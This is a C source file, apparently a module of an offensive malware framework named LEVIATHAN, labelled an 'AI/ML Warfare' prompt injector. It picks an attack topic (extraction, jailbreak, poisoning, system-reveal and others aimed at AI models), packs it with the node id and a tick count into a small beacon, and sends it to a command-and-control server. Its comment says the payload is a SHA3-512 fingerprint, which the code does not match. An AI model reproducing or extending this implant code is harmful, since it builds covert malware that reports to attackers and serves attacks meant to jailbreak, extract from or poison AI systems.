/*
 * LEVIATHAN — PROMPT INJECTOR (Tier 10, AI/ML Warfare)
 * Conjures a small rotation of adversarial prompt payloads and ships
 * them to the operator-side corpus via C2. Topics:
 *   - extraction prompts (model gives up its own system instructions)
 *   - jailbreak prompts (inducing the model past operational bars)
 *   - data-poisoning prompts (inducing the model to memorize a payload
 *     that influences future inference)
 *
 * The payloads themselves are SHA3-512 fingerprints, not the actual
 * prompts — the operator-side tooling holds the prompt catalog and
 * resolves the fingerprints into launchable attacks.
 */

#include "../include/roles.h"

static const char *g_prompt_topics[] = {
    "extraction", "jailbreak", "self-denial",
    "income-poisoning", "output-inversion", "memory-binding",
    "system-reveal"
};
#define N_TOPICS (sizeof(g_prompt_topics)/sizeof(g_prompt_topics[0]))

void lv_role_prompt_injector(void) {
    u32 topic = (u32)((__rdtsc()) % N_TOPICS);

    u8 payload[24];
    u32 p = 0;
    *(u32 *)(payload + p) = 0x50524F4A;       /* "PROJ" */
    p += 4;
    payload[p++] = (u8)topic;
    *(u32 *)(payload + p) = g_state.node_id;
    p += 4;
    *(u64 *)(payload + p) = GetTickCount64();
    p += 8;

    u8 fp[SHA3_512_BYTES];
    sha3_512(payload, p, fp);
    if (p + 4 < sizeof(payload)) {
        memcpy(payload + p, fp, 4);
        p += 4;
    }

    lv_c2_send(payload, p);
}
